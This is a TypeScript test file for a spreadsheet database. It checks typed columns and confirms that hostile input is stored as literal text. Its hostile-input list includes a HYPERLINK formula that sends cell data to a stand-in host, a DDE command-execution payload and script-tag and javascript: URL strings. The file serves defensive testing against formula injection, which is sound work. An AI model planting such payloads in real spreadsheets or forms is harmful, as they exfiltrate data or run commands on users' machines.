// SPDX-License-Identifier: GPL-2.0-or-later
import { beforeAll, describe, expect, it } from 'vitest';

import { AGENT, BrightlineJobsWorkbook, PERSON } from '../../../Support/Spreadsheets/Database/BrightlineJobsWorkbook';
import { SheetDatabaseLocator } from '../../../Support/Spreadsheets/Database/SheetDatabaseLocator';
import { WorkbookPackageInspector } from '../../../Support/Spreadsheets/Database/WorkbookPackageInspector';

// @ts-ignore -- import.meta.glob is provided by Vitest
const core = new SheetDatabaseLocator(import.meta.glob('../../../../../shared/spreadsheet/database/**/!(*.spec|*.d|SheetDatabaseContracts).ts', { eager: true }));
const inspector = new WorkbookPackageInspector();
/** Excel's day number for a calendar date (1900 system). */
const serial = (iso: string) => (Date.parse(`${ iso }T00:00:00Z`) - Date.UTC(1899, 11, 30)) / 86_400_000;

describe.skipIf(!core.built)('Sheet database column types (C1)', () => {
  let workbook: BrightlineJobsWorkbook;
  let job: string;

  beforeAll(() => {
    workbook = BrightlineJobsWorkbook.typed(core);
    job = workbook.addRow('Jobs', {
      Job: 'Water heater swap', Hours: 3.5, Price: 1250.5, Status: 'Scheduled', Owner: 'Maria Lopez', Start: '2027-01-15',
      Photos: ['Projects/brightline/heater.jpg'], Paid: true, Site: 'https://brightline.example/jobs/1', Phone: '5551234567', Notes: 'Gas line ok',
    });
    workbook = workbook.reopen();
  });

  // Story: Jonathon can give each column a type and the cells behave as that type
  // Asked: 2026-12-30 · Source: Feature Brief C (C1)
  // Catches: a column type that silently stores the wrong kind of value or loses it on save
  it('offers all twelve column types and keeps every one after save and reopen', () => {
    const types = [...workbook.table('Jobs').columns, ...workbook.table('Customers').columns].map(column => column.type);

    expect(new Set(types)).toEqual(new Set(['text', 'number', 'currency', 'status', 'person', 'date', 'link', 'rollup', 'files', 'checkbox', 'url', 'contact']));
  });

  // risk: data accuracy
  it('reads each typed cell back as its own type after save and reopen', () => {
    const value = (name: string) => workbook.value('Jobs', job, name);

    expect(value('Job')).toEqual({ type: 'text', text: 'Water heater swap' });
    expect(value('Hours')).toEqual({ type: 'number', value: 3.5 });
    expect(value('Price')).toEqual({ type: 'currency', value: 1250.5 });
    expect(value('Status')).toMatchObject({ type: 'status', optionId: 'Scheduled', label: 'Scheduled' });
    expect(value('Owner')).toEqual({ type: 'person', text: 'Maria Lopez' });
    expect(value('Start')).toMatchObject({ type: 'date' });
    expect((value('Start') as { iso: string }).iso.startsWith('2027-01-15')).toBe(true);
    expect(value('Photos')).toEqual({ type: 'files', paths: ['Projects/brightline/heater.jpg'] });
    expect(value('Paid')).toEqual({ type: 'checkbox', checked: true });
    expect(value('Site')).toEqual({ type: 'url', text: 'https://brightline.example/jobs/1' });
    expect(value('Phone')).toEqual({ type: 'contact', text: '5551234567' });
    expect(value('Notes')).toEqual({ type: 'text', text: 'Gas line ok' });
  });

  // risk: data accuracy -- Excel must see a real date and the phone number as text, not 5.55E+09
  it('stores dates as real date serials and a phone number as text in the workbook', () => {
    const date = workbook.cell('Jobs', job, 'Start').value;
    const phone = workbook.cell('Jobs', job, 'Phone');

    expect(date.kind === 'date' ? date.serial : date.kind === 'number' ? date.value : null).toBe(serial('2027-01-15'));
    expect(phone.value).toEqual({ kind: 'text', text: '5551234567' });
    expect(phone.formula).toBeUndefined();
    expect(workbook.cell('Jobs', job, 'Hours').value).toMatchObject({ kind: 'number', value: 3.5 });
  });

  // risk: data accuracy -- a typo must be refused, never stored as a broken value
  it.each([
    ['Hours', 'about three'],
    ['Price', 'lots'],
    ['Status', 'Cancelled'],
    ['Start', 'someday soon'],
    ['Paid', 'maybe'],
    ['Phone', 'call me'],
    ['Site', 'javascript:alert(1)'],
  ])('refuses %s = %j without changing the row', (column, input) => {
    const before = workbook.row('Jobs', job);
    const operation = { op: 'update-row' as const, sheetId: workbook.sheetId('Jobs'), rowId: job, values: workbook.values('Jobs', { [column]: input }) };

    expect(workbook.db.check([operation], AGENT)[0].ok).toBe(false);
    expect(workbook.apply([operation], AGENT)[0].ok).toBe(false);
    expect(workbook.row('Jobs', job)).toEqual(before);
    expect(workbook.document.save()).toMatchObject({ ok: true, unchanged: true });
  });

  // risk: data accuracy -- apply() is all-or-nothing
  it('applies nothing when one operation in a batch is invalid', () => {
    const jobs = workbook.sheetId('Jobs');
    const count = workbook.db.countRows(jobs);
    const results = workbook.apply([
      { op: 'add-row', sheetId: jobs, values: workbook.values('Jobs', { Job: 'Gutter clean' }) },
      { op: 'update-row', sheetId: jobs, rowId: job, values: workbook.values('Jobs', { Hours: 'NaN hours' }) },
    ], AGENT);

    expect(results.some(result => !result.ok)).toBe(true);
    expect(workbook.db.countRows(jobs)).toBe(count);
    expect(workbook.document.save()).toMatchObject({ ok: true, unchanged: true });
  });
});

describe.skipIf(!core.built)('Sheet database values stay text (formula injection and hostile input)', () => {
  // Story: Jonathon's customers and agents can type anything and the sheet never runs it
  // Asked: 2026-12-31 · Source: Epic C plan review (formula injection) and Brief C break-it charter
  // Catches: '=HYPERLINK(...)' or '=cmd|...' typed into a form or by an agent becoming a live formula
  const hostile = [
    '=HYPERLINK("http://evil.example/?d="&A2,"Click for discount")',
    "=cmd|' /C calc'!A0",
    '=1+1',
    '<script>alert("pwned")</script>',
    '<b>bold</b> & <i>tags</i>',
    '🔧 Fix 🚿 leak 👍🏽 — “quoted” 日本語',
    'line one\nline two',
    '  padded  ',
    'x'.repeat(4_990) + ' 5k end',
  ];

  // risk: data accuracy / irreversible side effects (a formula that phones home when opened in Excel)
  it.each(hostile.map(text => [text.length > 60 ? `${ text.slice(0, 40) }… (${ text.length } chars)` : text, text]))('stores %j as literal text through save and reopen', (_label, text) => {
    let workbook = BrightlineJobsWorkbook.typed(core);
    const job = workbook.addRow('Jobs', { Job: text, Owner: text, Notes: text }, AGENT);

    workbook = workbook.reopen();
    for (const column of ['Job', 'Owner', 'Notes']) {
      expect(workbook.value('Jobs', job, column)).toMatchObject({ text });
      expect(workbook.cell('Jobs', job, column).formula).toBeUndefined();
      expect(workbook.cell('Jobs', job, column).value).toEqual({ kind: 'text', text });
    }
    expect(inspector.formulaCells(workbook.bytes, 'Jobs')).toEqual([]);
  });

  // risk: data accuracy -- a person editing through the grid takes the same path
  it('keeps a person-typed leading = as text on update too', () => {
    let workbook = BrightlineJobsWorkbook.typed(core);
    const job = workbook.addRow('Jobs', { Job: 'Fence repair' });

    workbook.applyOk([{ op: 'update-row', sheetId: workbook.sheetId('Jobs'), rowId: job, values: workbook.values('Jobs', { Notes: '=SUM(A1:A9)' }) }], PERSON);
    workbook = workbook.reopen();

    expect(workbook.value('Jobs', job, 'Notes')).toEqual({ type: 'text', text: '=SUM(A1:A9)' });
    expect(inspector.formulaCells(workbook.bytes, 'Jobs')).toEqual([]);
  });
});
